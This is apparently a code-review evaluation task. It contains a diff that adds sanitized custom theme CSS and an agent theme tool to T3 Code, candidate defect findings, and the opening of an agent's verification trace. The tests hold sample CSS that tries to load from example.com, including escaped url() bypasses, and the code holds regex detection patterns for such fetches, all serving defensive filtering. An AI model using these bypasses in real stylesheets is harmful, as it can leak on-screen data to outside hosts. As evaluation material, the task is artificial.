+            ...(cssForSave ? { css: cssForSave } : {}),
           }),
         );
       }
@@ -1207,6 +1226,26 @@ export function ThemeEditorPanel({
               {renderColorsHeader()}
               {renderColorFields()}
             </div>
+            <div className="space-y-2">
+              <Button
+                aria-expanded={cssOpen}
+                size="xs"
+                variant="ghost"
+                onClick={() => setCssOpen(!cssOpen)}
+              >
+                {cssOpen ? <ChevronDownIcon /> : <ChevronRightIcon />}
+                Custom CSS
+              </Button>
+              {cssOpen ? (
+                <>
+                  <p className="text-xs text-muted-foreground">
+                    Saved with this theme and included when you export it. Web and desktop only.
+                    Rules that load remote files are ignored.
+                  </p>
+                  <ThemeCssEditor value={css} onChange={setCss} />
+                </>
+              ) : null}
+            </div>
           </div>
           <div className="flex items-center justify-end gap-2 border-t border-border/70 px-3 py-2">
             <Button size="sm" variant="ghost" onClick={() => onOpenChange(false)}>
diff --git a/apps/web/src/themeCss.browser.test.ts b/apps/web/src/themeCss.browser.test.ts
new file mode 100644
index 000000000..882fca4bc
--- /dev/null
+++ b/apps/web/src/themeCss.browser.test.ts
@@ -0,0 +1,31 @@
+import { expect, it } from "vite-plus/test";
+
+import { applyThemeCss } from "./themeCss";
+
+it("applies theme CSS and drops every rule that would load a remote file", () => {
+  const probe = document.createElement("div");
+  probe.dataset.themeCssProbe = "";
+  document.body.append(probe);
+  using _probe = { [Symbol.dispose]: () => probe.remove() };
+  using _css = { [Symbol.dispose]: () => applyThemeCss(undefined) };
+
+  applyThemeCss(`
+    @import url(https://example.com/sheet.css);
+    :root { --leak: u\\72l(https://example.com/a); }
+    [data-theme-css-probe] {
+      color: rgb(1, 2, 3);
+      background-image: u\\72l(https://example.com/b);
+      list-style-image: var(--leak);
+      @media (min-width: 0px) { cursor: url(https://example.com/c), auto; }
+    }
+  `);
+
+  const style = getComputedStyle(probe);
+  expect(style.color).toBe("rgb(1, 2, 3)");
+  expect(style.backgroundImage).toBe("none");
+  expect(style.listStyleImage).toBe("none");
+  expect(style.cursor).toBe("auto");
+
+  applyThemeCss(undefined);
+  expect(getComputedStyle(probe).color).not.toBe("rgb(1, 2, 3)");
+});
diff --git a/apps/web/src/themeCss.ts b/apps/web/src/themeCss.ts
new file mode 100644
index 000000000..b57b5e027
--- /dev/null
+++ b/apps/web/src/themeCss.ts
@@ -0,0 +1,38 @@
+import { themeCssValueFetches } from "@t3tools/shared/themeCss";
+
+// Theme CSS comes from imported files and from agents, so it must not fetch: a
+// url() on an attribute selector can send what is on screen to another host.
+// The browser parses the text first, so the checks see normalized values and
+// CSS escapes in a function name cannot dodge them.
+
+let themeSheet: CSSStyleSheet | null = null;
+let appliedCss = "";
+
+function stripFetches(rules: CSSRuleList): void {
+  for (const rule of rules) {
+    if ("style" in rule && rule.style instanceof CSSStyleDeclaration) {
+      const style = rule.style;
+      for (let index = style.length - 1; index >= 0; index--) {
+        const property = style.item(index);
+        if (themeCssValueFetches(property, style.getPropertyValue(property))) {
+          style.removeProperty(property);
+        }
+      }
+    }
+    if ("cssRules" in rule && rule.cssRules instanceof CSSRuleList) stripFetches(rule.cssRules);
+  }
+}
+
+export function applyThemeCss(css: string | undefined): void {
+  if (typeof document === "undefined" || typeof CSSStyleSheet === "undefined") return;
+  const next = css ?? "";
+  if (next === appliedCss) return;
+  appliedCss = next;
+  if (!themeSheet) {
+    // Adopted sheets order after the document's own, and they cannot hold @import.
+    themeSheet = new CSSStyleSheet();
+    document.adoptedStyleSheets = [...document.adoptedStyleSheets, themeSheet];
+  }
+  themeSheet.replaceSync(next);
+  stripFetches(themeSheet.cssRules);
+}
diff --git a/apps/web/src/themeCssHooks.test.ts b/apps/web/src/themeCssHooks.test.ts
new file mode 100644
index 000000000..27d142108
--- /dev/null
+++ b/apps/web/src/themeCssHooks.test.ts
@@ -0,0 +1,28 @@
+// @effect-diagnostics nodeBuiltinImport:off - a plain test that scans the source tree once.
+import * as NodeFS from "node:fs";
+import * as NodePath from "node:path";
+
+import { THEME_CSS_HOOKS } from "@t3tools/shared/themeCss";
+import { expect, it } from "vite-plus/test";
+
+const sourceDirectory = import.meta.dirname;
+const source = NodeFS.readdirSync(sourceDirectory, { recursive: true, encoding: "utf8" })
+  .filter((file) => /\.(tsx?|css)$/.test(file) && !file.includes(".test."))
+  .map((file) => NodeFS.readFileSync(NodePath.join(sourceDirectory, file), "utf8"))
+  .join("\n");
+
+/** How the selector's hook is written in source: an attribute, a slot value, or a class name. */
+function sourcePattern(selector: string): RegExp {
+  const slot = /^\[data-slot="([a-z-]+)"\]$/.exec(selector)?.[1];
+  if (slot) return new RegExp(`data-slot["']?\\s*[:=]\\s*["']${slot}["']`);
+  const attribute = /^\[(data-[a-z-]+)/.exec(selector)?.[1];
+  return new RegExp(`\\b${attribute ?? selector.slice(1)}\\b`);
+}
+
+// Theme CSS and the agent guide rely on these selectors. Rename one in the guide too.
+it.each(THEME_CSS_HOOKS.map((hook) => hook.selector))(
+  "%s is still in the web source",
+  (selector) => {
+    expect(source).toMatch(sourcePattern(selector));
+  },
+);
diff --git a/apps/web/src/themePalette.test.ts b/apps/web/src/themePalette.test.ts
index 5069cf4f8..daa6962ee 100644
--- a/apps/web/src/themePalette.test.ts
+++ b/apps/web/src/themePalette.test.ts
@@ -271,8 +271,10 @@ describe("theme files", () => {
       variants: {
         dark: { canvas: "#101827", text: "#eef5ff" },
       },
+      css: "[data-chat-header] { border-bottom: 1px solid red; }",
     });
 
+    expect(JSON.parse(serializeThemeFile(theme)).css).toBe(theme.css);
     expect(getThemeModes(theme)).toEqual(["light", "dark"]);
     expect(getThemeColorsForMode(theme, "dark")).toMatchObject({
       canvas: canonical("#101827"),
diff --git a/apps/web/src/themePalette.ts b/apps/web/src/themePalette.ts
index c86d13503..b5191ebc0 100644
--- a/apps/web/src/themePalette.ts
+++ b/apps/web/src/themePalette.ts
@@ -1,5 +1,5 @@
 import { pipe } from "effect/Function";
-import type { EnvironmentTheme } from "@t3tools/contracts";
+import { THEME_CSS_MAX_LENGTH, type EnvironmentTheme } from "@t3tools/contracts";
 import * as Equal from "effect/Equal";
 import * as Option from "effect/Option";
 import * as Schema from "effect/Schema";
@@ -30,6 +30,7 @@ import {
 } from "./lib/contextChipAccents";
 
 import { appAtomRegistry, subscribeAtomChanges } from "./rpc/atomRegistry";
+import { applyThemeCss } from "./themeCss";
 import { themeServerEnvironmentThemesAtom } from "./state/server";
 
 export { EMBER_THEME, GROVE_THEME, IRIS_THEME, OCEAN_THEME, T3_CHAT_THEME, THEME_COLOR_ROLES };
@@ -65,6 +66,7 @@ export type ThemeFile = Readonly<{
   variants?: ThemeVariantOverrides;
   collection?: ThemeCollection;
   managed?: boolean;
+  css?: string;
 }>;
 
 const customThemeListeners = new Set<() => void>();
@@ -120,6 +122,10 @@ function isThemeLabel(value: unknown): value is string {
   return typeof value === "string" && value.trim().length > 0 && value.trim().length <= 48;
 }
 
+function isThemeCss(value: unknown): value is string {
+  return typeof value === "string" && value.length <= THEME_CSS_MAX_LENGTH;
+}
+
 function parseThemeCollection(value: unknown): ThemeCollection | undefined {
   return isRecord(value) &&
     typeof value.id === "string" &&
@@ -184,6 +190,7 @@ function parseStoredTheme(value: unknown): ThemeDefinition | null {
     ...(variants ? { variants } : {}),
     ...(collection ? { collection } : {}),
     ...(value.managed === true ? { managed: true } : {}),
+    ...(isThemeCss(value.css) && value.css.length > 0 ? { css: value.css } : {}),
   };
 }
 
@@ -287,6 +294,7 @@ function environmentThemeDefinition(theme: EnvironmentTheme): ThemeDefinition {
     theme.variants === undefined
       ? { managed: true }
       : {}),
+    ...(theme.css ? { css: theme.css } : {}),
   };
 }
 
@@ -1496,6 +1504,10 @@ export function parseThemeFile(value: unknown): ThemeDefinition {
     throw new Error("Theme collections need a valid id and label.");
   }
 
+  if (value.css !== undefined && !isThemeCss(value.css)) {
+    throw new Error(`Theme CSS must be text of ${THEME_CSS_MAX_LENGTH} characters or fewer.`);
+  }
+
   const fallback = getDefaultThemeColors(appearance);
   const variants: Partial<Record<ThemeAppearance, ThemeColors>> = {};
   if (value.variants !== undefined) {
@@ -1523,6 +1535,7 @@ export function parseThemeFile(value: unknown): ThemeDefinition {
     ...(Object.keys(variants).length > 0 ? { variants } : {}),
     ...(collection ? { collection } : {}),
     ...(value.managed === true ? { managed: true } : {}),
+    ...(value.css ? { css: value.css } : {}),
   };
 }
 
@@ -1537,6 +1550,7 @@ export function serializeThemeFile(theme: ThemeDefinition): string {
     ...(canonicalTheme.variants ? { variants: canonicalTheme.variants } : {}),
     ...(canonicalTheme.collection ? { collection: canonicalTheme.collection } : {}),
     ...(canonicalTheme.managed ? { managed: true } : {}),
+    ...(canonicalTheme.css ? { css: canonicalTheme.css } : {}),
   };
   return `${JSON.stringify(file, null, 2)}\n`;
 }
@@ -1612,7 +1626,11 @@ export function getThemeColorVariable(role: ThemeColorRole): string {
 export const THEME_PREVIEW_ID = "__preview";
 
 /** Callers must restore the stored theme with refreshTheme when the draft closes. */
-export function applyThemeColorPreview(colors: ThemeColors, appearance: ThemeAppearance): void {
+export function applyThemeColorPreview(
+  colors: ThemeColors,
+  appearance: ThemeAppearance,
+  css?: string,
+): void {
   if (typeof document === "undefined") return;
   const root = document.documentElement;
   if (!root?.style) return;
@@ -1623,6 +1641,7 @@ export function applyThemeColorPreview(colors: ThemeColors, appearance: ThemeApp
     if (isThemeColor(value)) root.style.setProperty(APP_THEME_VARIABLES[role], value);
   }
   applyContextChipVariables(root, colors);
+  applyThemeCss(css);
   setThemePreviewAppearance(appearance);
 }
 
@@ -1634,6 +1653,7 @@ export function applyThemePalette(theme: ThemePreference, appearance?: ThemeAppe
 
   setThemePreviewAppearance(null);
   const palette = getThemeDefinition(theme);
+  applyThemeCss(palette?.css);
 
   if (palette) {
     root.dataset.themeId = palette.id;
diff --git a/docs/user/appearance.md b/docs/user/appearance.md
index b27173dd6..2f81f94e5 100644
--- a/docs/user/appearance.md
+++ b/docs/user/appearance.md
@@ -54,6 +54,31 @@ On web and desktop, choose **Create theme** to adjust a palette, or import a T3
 theme. The theme editor's color picker lets you select an area of the app to find the color to
 change. Export your theme as JSON to share it.
 
+### Custom CSS
+
+For a change that colors cannot make, open **Custom CSS** in the theme editor. The CSS is saved with
+the theme, applies after T3 Code's own styles on web and desktop, and is included in exports. Use
+`.dark` or `:root:not(.dark)` to target one appearance.
+
+Custom CSS cannot load files. `@import`, `image-set()`, and `url()` are ignored, except `url()`
+with a `data:` address or an `#id`. This keeps an imported theme from sending what is on your screen
+to another site.
+
+Class names in the app change between releases. For rules that keep working, target `data-slot`
+and other `data-` attributes, such as `[data-chat-header]` or `[data-slot="button"]`.
+
+If a rule hides something you need, run `t3 theme set t3-chat` on the server to switch to a
+built-in theme, or press **Cmd+Option+A** on macOS or **Ctrl+Alt+A** on Windows/Linux to pick
+another theme.
+
+### Ask an agent
+
+An agent on the same machine as the server can restyle T3 Code for you. Ask it to change the look,
+for example "make T3 Code's chat header taller" or "give T3 Code a solarized theme". It publishes
+an [environment theme](#environment-themes) with colors and CSS, and web and desktop clients of that
+server switch to it. The thread must run in Full access. Ask the agent to set a built-in theme to
+undo it.
+
 ## Environment themes
 
 Environment themes and defaults come from the server serving your web app or the desktop app's
@@ -103,7 +128,7 @@ For an integration that generates a palette, this shorter format also works:
 
 Set `appearance` to `light` or `dark` and supply hex colors for `canvas` and `accent`. T3 Code
 generates the rest. The optional `colors` overrides use the names in the theme editor's advanced
-view.
+view. An optional `css` string adds [custom CSS](#custom-css).
 
 Write updates to a temporary file and rename it into place so clients never read a partial theme.
 Invalid files are not published.
diff --git a/evals/mcp-tool-use/cases/themes.ndjson b/evals/mcp-tool-use/cases/themes.ndjson
new file mode 100644
index 000000000..32b19882c
--- /dev/null
+++ b/evals/mcp-tool-use/cases/themes.ndjson
@@ -0,0 +1,2 @@
+{"id": "restyle-t3-code-uses-theme-set", "area": "themes", "kind": "guard", "pattern": "restyle T3 Code itself", "experience": "Asked to change how T3 Code itself looks, an agent reads the theme guide, then publishes a theme with t3_theme_set. It does not write theme files by hand or edit the project.", "rule": "t3_theme_set: Restyle T3 Code itself, only when the user asks.", "privacy": "commit-safe", "source": {"pullRequest": "https://github.com/pingdotgg/t3code/pull/29293", "note": "A user needed a look the app had no setting for."}, "setup": {"role": "top", "mocks": {"t3_theme_read": {"current": "", "builtIn": ["t3-chat", "grove", "ocean", "ember", "iris"], "published": [], "guide": "Themes restyle T3 Code on web and desktop. `canvas` and `accent` (hex) derive a full palette. `css` applies after the app's styles."}, "t3_theme_set": {"themeId": "night-terminal", "published": true}}}, "prompt": "Make T3 Code itself look like a late-night terminal: near-black background with a green accent.", "expect": {"calls": [{"tool": "t3_theme_set"}], "order": ["t3_theme_read", "t3_theme_set"]}, "maxSteps": 6}
+{"id": "control-project-theme-edit-leaves-t3-code-alone", "area": "themes", "kind": "control", "pattern": "ordinary task: edit the project's own theme", "experience": "The user's project has a theme of its own. A request to change it is a file edit. T3 Code's look must not change.", "rule": "t3_theme_set: Restyle T3 Code itself, only when the user asks.", "privacy": "commit-safe", "setup": {"role": "top", "world": {"files": {"src/theme.css": ":root { --accent: #3b82f6; }\n.dark { --accent: #60a5fa; }\n"}}}, "prompt": "Change the dark theme accent to green.", "expect": {"notCalls": ["t3_theme_set", "t3_theme_read"]}, "maxSteps": 6}
diff --git a/evals/mcp-tool-use/run.ts b/evals/mcp-tool-use/run.ts
index 0ca13fe14..75b0810eb 100644
--- a/evals/mcp-tool-use/run.ts
+++ b/evals/mcp-tool-use/run.ts
@@ -64,6 +64,7 @@ import {
   CHILD_PULL_REQUEST_REPORT_NEXT,
   PullRequestsToolkit,
 } from "../../apps/server/src/mcp/toolkits/pullRequests/tools.ts";
+import { ThemeToolkit } from "../../apps/server/src/mcp/toolkits/theme/tools.ts";
 import { ThreadToolkit } from "../../apps/server/src/mcp/toolkits/thread/tools.ts";
 import { WorktreeToolkit } from "../../apps/server/src/mcp/toolkits/worktree/tools.ts";
 import {
@@ -441,6 +442,7 @@ const t3SourceTools: ReadonlyArray<Tool.Any> = [
   AttachmentToolkit,
   ProjectToolkit,
   EnvironmentToolkit,
+  ThemeToolkit,
   PreviewControlsToolkit,
   WorktreeToolkit,
   PullRequestsToolkit,
diff --git a/packages/client-runtime/src/t3ToolSummary.ts b/packages/client-runtime/src/t3ToolSummary.ts
index 1d57c1f0c..46b3e3ace 100644
--- a/packages/client-runtime/src/t3ToolSummary.ts
+++ b/packages/client-runtime/src/t3ToolSummary.ts
@@ -355,6 +355,12 @@ export function summarizeT3ToolCalls(
     case "environment-update":
       label = phrase("Updated", "update", `environment preferences ${times}`);
       break;
+    case "theme-read":
+      label = phrase("Checked", "check", `themes ${times}`);
+      break;
+    case "theme-set":
+      label = phrase("Set", "set", `the theme ${times}`);
+      break;
     case "environment-links":
       label = phrase("Listed", "list", `linked environments ${times}`);
       break;
diff --git a/packages/client-runtime/src/work-log/presentation.ts b/packages/client-runtime/src/work-log/presentation.ts
index e2097ed4a..1b169848e 100644
--- a/packages/client-runtime/src/work-log/presentation.ts
+++ b/packages/client-runtime/src/work-log/presentation.ts
@@ -550,6 +550,7 @@ function summaryActionPriority(action: ToolGroupAction | T3McpToolSummaryAction)
     case "project-delete":
     case "project-clone":
     case "environment-update":
+    case "theme-set":
     case "attachment-prepare":
     case "attachment-discard":
     case "attachment-send":
diff --git a/packages/contracts/src/server.ts b/packages/contracts/src/server.ts
index 3449b01b9..f9c175d25 100644
--- a/packages/contracts/src/server.ts
+++ b/packages/contracts/src/server.ts
@@ -617,6 +617,8 @@ const EnvironmentThemeColors = Schema.Record(
   TrimmedNonEmptyString.check(Schema.isMaxLength(64)),
 );
 
+export const THEME_CSS_MAX_LENGTH = 20_000;
+
 const environmentThemeFields = {
   version: Schema.optional(Schema.Literal(1)),
   name: TrimmedNonEmptyString.check(Schema.isMaxLength(48)),
@@ -631,6 +633,8 @@ const environmentThemeFields = {
       dark: Schema.optional(EnvironmentThemeColors),
     }),
   ),
+  /** Custom styles for web and desktop clients. */
+  css: Schema.optional(Schema.String.check(Schema.isMaxLength(THEME_CSS_MAX_LENGTH))),
 };
 
 export const EnvironmentThemeFile = Schema.Struct(environmentThemeFields);
diff --git a/packages/contracts/src/settings.ts b/packages/contracts/src/settings.ts
index 2844c8181..c90b96dd5 100644
--- a/packages/contracts/src/settings.ts
+++ b/packages/contracts/src/settings.ts
@@ -1898,6 +1898,8 @@ export const ServerSettingsPatch = Schema.Struct({
   automaticGitFetchInterval: Schema.optionalKey(Schema.DurationFromMillis),
   providerHealthRefreshInterval: Schema.optionalKey(Schema.DurationFromMillis),
   backgroundActivityProfile: Schema.optionalKey(BackgroundActivityProfile),
+  defaultTheme: Schema.optionalKey(DefaultThemePreference),
+  defaultThemeSetAt: Schema.optionalKey(Schema.String.check(Schema.isMaxLength(64))),
   environmentIcon: Schema.optionalKey(Schema.NullOr(EnvironmentMachineKind)),
   defaultThreadEnvMode: Schema.optionalKey(Schema.NullOr(ThreadEnvMode)),
   newWorktreesStartFromOrigin: Schema.optionalKey(Schema.Boolean),
diff --git a/packages/shared/package.json b/packages/shared/package.json
index f5f769236..c57945664 100644
--- a/packages/shared/package.json
+++ b/packages/shared/package.json
@@ -35,6 +35,10 @@
       "types": "./src/themePalettes.ts",
       "import": "./src/themePalettes.ts"
     },
+    "./themeCss": {
+      "types": "./src/themeCss.ts",
+      "import": "./src/themeCss.ts"
+    },
     "./themePreview": {
       "types": "./src/themePreview.ts",
       "import": "./src/themePreview.ts"
diff --git a/packages/shared/src/t3McpToolPresentation.ts b/packages/shared/src/t3McpToolPresentation.ts
index 7a6c2fab9..4fa591f75 100644
--- a/packages/shared/src/t3McpToolPresentation.ts
+++ b/packages/shared/src/t3McpToolPresentation.ts
@@ -55,6 +55,8 @@ export type T3McpToolSummaryAction =
   | "environment-link"
   | "environment-unlink"
   | "environment-update"
+  | "theme-read"
+  | "theme-set"
   | "attachment-prepare"
   | "attachment-discard"
   | "attachment-send"
@@ -354,6 +356,8 @@ const T3_MCP_TOOLS: Readonly<Record<string, T3McpToolDefinition>> = {
     ["Update", "Updating", "Updated", "environment preferences"],
     "environment-update",
   ),
+  t3_theme_read: tool(["Read", "Reading", "Read", "themes"], "theme-read"),
+  t3_theme_set: tool(["Set", "Setting", "Set", "the theme"], "theme-set"),
   t3_thread_launch: tool(["Launch", "Launching", "Launched", "a project thread"], "thread-create"),
   t3_project_list: tool(["List", "Listing", "Listed", "projects"], "project-list"),
   t3_project_read: tool(["Read", "Reading", "Read", "a project"], "project-read"),
diff --git a/packages/shared/src/themeCss.test.ts b/packages/shared/src/themeCss.test.ts
new file mode 100644
index 000000000..f7d43fa57
--- /dev/null
+++ b/packages/shared/src/themeCss.test.ts
@@ -0,0 +1,21 @@
+import { describe, expect, it } from "vite-plus/test";
+
+import { themeCssValueFetches } from "./themeCss.ts";
+
+describe("themeCssValueFetches", () => {
+  it.each([
+    ["background-image", 'url("https://example.com/a")', true],
+    ["background-image", 'url("/api/thing")', true],
+    ["background-image", 'image-set("https://example.com/a" 1x)', true],
+    // An unparsed value keeps its escapes, so an escaped function name hides in it.
+    ["--leak", "u\\72l(https://example.com/a)", true],
+    ["background-image", "im\\61ge-set(var(--leak) 1x)", true],
+    ["background-image", 'url("data:image/png;base64,AA")', false],
+    ["filter", 'url("#blur")', false],
+    ["background-image", "var(--pattern)", false],
+    ["content", '"\\201C"', false],
+    ["color", "red", false],
+  ])("%s: %s", (property, value, fetches) => {
+    expect(themeCssValueFetches(property, value)).toBe(fetches);
+  });
+});
diff --git a/packages/shared/src/themeCss.ts b/packages/shared/src/themeCss.ts
new file mode 100644
index 000000000..ebdf7d595
--- /dev/null
+++ b/packages/shared/src/themeCss.ts
@@ -0,0 +1,70 @@
+import { THEME_COLOR_ROLES } from "./themePalettes.ts";
+
+const FETCHES_BY_STRING = /image-set\(|\bsrc\(/i;
+const URL_NOT_LOCAL = /url\((?!\s*["']?\s*(?:data:|#))/i;
+// Custom properties and var() values stay unparsed until use, so escapes survive in them.
+const UNPARSED_VALUE = /var\(|env\(|attr\(/i;
+
+/** Whether one parsed declaration can load a remote file. Clients drop those declarations. */
+export function themeCssValueFetches(property: string, value: string): boolean {
+  if (FETCHES_BY_STRING.test(value)) return true;
+  const unparsed = property.startsWith("--") || UNPARSED_VALUE.test(value);
+  if (unparsed && value.includes("\\")) return true;
+  return URL_NOT_LOCAL.test(value);
+}
+
+/** A text check for early feedback. CSS escapes can dodge it; the client check is the guard. */
+export function themeCssLoadsRemoteFiles(css: string): boolean {
+  return /@import/i.test(css) || FETCHES_BY_STRING.test(css) || URL_NOT_LOCAL.test(css);
+}
+
+/**
+ * Selectors that theme CSS may rely on. Other class names are Tailwind utilities and change
+ * between releases. themeCss.test.ts in apps/web fails when one of these leaves the source.
+ */
+export const THEME_CSS_HOOKS = [
+  { selector: '[data-slot="sidebar"]', styles: "app sidebar" },
+  { selector: "[data-thread-item]", styles: "sidebar thread row" },
+  { selector: "[data-chat-header]", styles: "chat header" },
+  { selector: ".messages-timeline-scroll", styles: "chat scroller" },
+  { selector: "[data-timeline-row-kind]", styles: 'chat row, such as ="message" or ="work"' },
+  { selector: '[data-message-role="user"]', styles: "user message row" },
+  { selector: "[data-user-message-bubble]", styles: "user message bubble" },
+  { selector: '[data-message-role="assistant"]', styles: "assistant message row" },
+  { selector: ".chat-markdown", styles: "assistant text" },
+  { selector: ".chat-markdown-codeblock", styles: "code block" },
+  { selector: "[data-chat-composer-form]", styles: "composer" },
+  { selector: ".composer-tiptap", styles: "composer text" },
+  { selector: "[data-thread-details-card]", styles: "thread details card" },
+  { selector: "[data-thread-terminal-drawer]", styles: "terminal drawer" },
+  { selector: "[data-settings-page-scroll]", styles: "settings page" },
+  { selector: '[data-slot="button"]', styles: "button" },
+  { selector: '[data-slot="input"]', styles: "text input" },
+  { selector: '[data-slot="switch"]', styles: "switch" },
+  { selector: '[data-slot="select-trigger"]', styles: "select" },
+  { selector: '[data-slot="dialog-popup"]', styles: "dialog" },
+  { selector: '[data-slot="popover-popup"]', styles: "popover" },
+  { selector: '[data-slot="menu-popup"]', styles: "menu" },
+  { selector: '[data-slot="tooltip-popup"]', styles: "tooltip" },
+  { selector: '[data-slot="scroll-area-scrollbar"]', styles: "overlay scrollbar" },
+  { selector: '[data-slot="scroll-area-thumb"]', styles: "overlay scrollbar thumb" },
+] as const;
+
+/** What an agent needs to restyle the app. `t3_theme_read` returns it. */
+export const THEME_GUIDE = [
+  "Themes restyle T3 Code on web and desktop. Mobile does not use them.",
+  "",
+  "Colors: `canvas` and `accent` (hex) derive a full palette. `colors` overrides single roles, and `variants.light` or `variants.dark` does that for the other appearance. Prefer colors over CSS.",
+  `Roles: ${THEME_COLOR_ROLES.join(", ")}.`,
+  "",
+  "CSS: `css` applies after the app's styles. Use `.dark` or `:root:not(.dark)` for one appearance.",
+  "It cannot load files: no @import, no image-set(), and url() only with data: or #id.",
+  "It cannot reach the terminal text, the file tree, or diff internals. Use color roles for those.",
+  "Native scrollbars take `::-webkit-scrollbar` and `::-webkit-scrollbar-thumb`.",
+  "",
+  "Stable selectors (other class names change between releases, so do not use them):",
+  ...THEME_CSS_HOOKS.map((hook) => `- ${hook.selector}: ${hook.styles}`),
+  "",
+  "You cannot see the result. Make small changes, then ask the user how it looks.",
+  "To undo, set a built-in theme: t3-chat, grove, ocean, ember, or iris.",
+].join("\n");
diff --git a/packages/shared/src/themePalettes.ts b/packages/shared/src/themePalettes.ts
index 19e321c58..00a6a9ac4 100644
--- a/packages/shared/src/themePalettes.ts
+++ b/packages/shared/src/themePalettes.ts
@@ -103,6 +103,8 @@ export type ThemeDefinition = Readonly<{
   collection?: Readonly<{ id: string; label: string }>;
   sidebarArtwork?: boolean;
   managed?: boolean;
+  /** Custom styles for web and desktop. */
+  css?: string;
 }>;
 
 export const T3_CODE_LIGHT_THEME_COLORS: ThemeColors = {
```

# Candidates

[15] apps/server/src/mcp/toolkits/theme/handlers.ts:41 t3_theme_set silently overwrites a published theme the user created by hand
If an agent picks a themeId that matches an existing published theme, for example one installed with `t3 theme set ./nightfall.json`, publish renames the new file over it. Unlike the CLI, there is no backup or rollback, and the guide does not warn that the id is taken. The user's own theme file is lost and cannot be recovered through any tool, because there is no unpublish or restore tool.

[16] apps/server/src/mcp/toolkits/theme/handlers.ts:42 Disk failures are reported to the agent as invalid_request
Every EnvironmentThemePublishError becomes OrchestratorMcpFailure code `invalid_request`. That includes `not-published`, which also covers an unwritable directory, a full disk and rename errors. Other handlers map server-side failures with `unavailable`. An agent that receives invalid_request for a filesystem fault will assume its theme input was wrong and keep rewriting it, when it should report a server problem.

[17] apps/server/src/mcp/toolkits/theme/handlers.ts:49 Account for local themes shadowing the published theme
If a client already has a locally saved custom theme with the agent's chosen ID, publishing that ID and setting it as the default succeeds, but getThemeDefinition resolves local custom themes before environment themes. That client applies its old local colors and CSS rather than the agent's published theme, while another client without the collision switches correctly.

[18] apps/server/src/mcp/toolkits/theme/handlers.ts:53 A local theme with the same ID shadows the published theme
If a client already has a locally saved custom theme named, for example, `agent-look`, publishing and selecting an environment theme with that ID reports success but resolves to the local theme on that client. `getThemeDefinition` checks custom themes before environment themes, so the requested colors and CSS do not appear; other clients without the collision can show a different result.

[19] apps/server/src/mcp/toolkits/theme/handlers.ts:53 Account for local themes shadowing a published theme ID
If a client already has a locally saved theme with the agent's chosen ID, t3_theme_set publishes the environment theme and reports success, but getThemeDefinition resolves custom themes before environment themes. That client applies its local colors and CSS instead of the published result. Different clients can therefore show different themes after the same successful call.

# Task

For each candidate, go to the code and give one verdict:

- **confirmed**: you can name the input or state that triggers it and the wrong result, and quote the line that causes it. The pull request introduces it, or makes an existing defect newly reachable.
- **plausible**: the mechanism is real in the code, but you cannot establish the trigger from the code alone (timing, environment, configuration, an external tool's behavior). Say what would confirm it.
- **refuted**: the code does not do that, a guard elsewhere prevents it (quote the guard), or the candidate is not a defect for one of the reasons below.

A candidate is not a defect when:

- It is an optional improvement, hardening or robustness: the code works as intended; it could be better. This does not cover state kept in a longer-lived scope than the thing it describes: when a new lifetime starts with the previous one's state, that is a defect.
- The behavior is deliberate, visible from a comment, a test that asserts it, or the pull request description.
- The behavior is pre-existing: it was the same before this pull request, and this change did not make it worse or newly reachable.
- It is about documentation, naming, style, comments or a message's wording, unless the wording claims a behavior the code does not have in a way that misleads the user.
- It is about test or evaluation harness conventions: how strict a check is, how a fixture is shaped, which cases a suite covers. This does not cover a stand-in that behaves differently from the code it replaces in a way a test depends on: that is a defect.
- It is about performance, unless it is unbounded or blocks a hot path.
- It is a general limitation of the whole codebase (version skew, startup races) that this pull request does not create.

One verdict states one defect: one trigger, one wrong result, one fix. Two candidates that describe the same defect get one verdict: give the second one `"same_as"` with the index of the first. Two different defects at the same place get a verdict each. When one candidate bundles several defects that need different fixes, give each defect its own verdict with the same candidate index.

# Rules

1. The evaluation is frozen at 2026-11-12T04:44:52-08:00. Do not read the review comments, discussion or later commits of pull request #35247. Do not use content created after 2026-11-12T04:44:52-08:00.
2. Your full trace is published.

# Output

End your answer with one JSON code block, and nothing after it. Give every candidate index once:

```json
{"verdicts": [{"candidate": 0, "verdict": "confirmed", "file": "path", "line": 123, "title": "one line", "body": "the trigger, the wrong result, and the quoted line", "reason": "short"}, {"candidate": 1, "verdict": "refuted", "same_as": null, "reason": "short, with the quoted line or guard"}]}
```

````

## Turn 1

Thinking:

```
Next I'll check the code to confirm these candidates. Candidates 17 through 19 are duplicates of each other, so I'm treating them as one.


```

**grep** (completed)

```json
{
  "pattern": "function getThemeDefinition|getCustomThemes\\(|environmentThemeDefinition\\(",
  "path": "apps/web/src/themePalette.ts"
}
```

Output:

```
Found 4 matches
/work/apps/web/src/themePalette.ts:
  Line 250: export function getCustomThemes(): ReadonlyArray<ThemeDefinition> {

  Line 270: function environmentThemeDefinition(theme: EnvironmentTheme): ThemeDefinition {

  Line 1197: export function getThemeDefinition(theme: ThemePreference): ThemeDefinition | null {

  Line 1201:     getCustomThemes().find((definition) => definition.id === themeId) ??

```

**grep** (completed)

```json
{
  "pattern": "unavailable|invalid_request",
  "path": "apps/server/src/mcp",
  "limit": 60
}
```

Output:

```
Found 60 matches
/work/apps/server/src/mcp/WorktreeMcpService.test.ts:
  Line 506:       expect(error.code).toBe("invalid_request");

  Line 611:       expectTypedFailure(exit, { _tag: "WorktreeMcpFailure", code: "invalid_request" });


/work/apps/server/src/mcp/threadAccess.ts:
  Line 41: export const unavailable = () =>

  Line 53:     ? new OrchestratorMcpFailure({ code: "invalid_request", message: error.message })

  Line 62:       : unavailable();

  Line 100:     .pipe(Effect.mapError(unavailable));

  Line 188:   const shell = yield* context.threads.getThreadShell(targetId).pipe(Effect.mapError(unavailable));

  Line 203:           : unavailable(),


/work/apps/server/src/mcp/McpToolAccess.ts:
  Line 34:   unavailable,

  Line 209:             .pipe(Effect.mapError(unavailable));

  Line 298:           code: "invalid_request",


/work/apps/server/src/mcp/delegatedTaskModes.ts:
  Line 61:         code: "invalid_request",


/work/apps/server/src/mcp/OrchestratorMcpService.test.ts:
  Line 65: import { buildUnavailableProviderSnapshot } from "../provider/unavailableProviderSnapshot.ts";

  Line 1828:   it.effect.each(["already advertised", "newly advertised", "still unavailable"] as const)(

  Line 1880:                 return [provider(availability === "still unavailable" ? "muse-spark-1.3" : model)];

  Line 1897:           if (availability === "still unavailable") {

  Line 1899:             assert.equal(error.code, "model_unavailable");

  Line 1960:         assert.equal(byInstance.code, "provider_unavailable");

  Line 1971:         assert.equal(byDriver.code, "provider_unavailable");

  Line 2360:             assert.equal(freshError.code, "provider_unavailable");

  Line 2367:             assert.equal(promptError.code, "invalid_request");

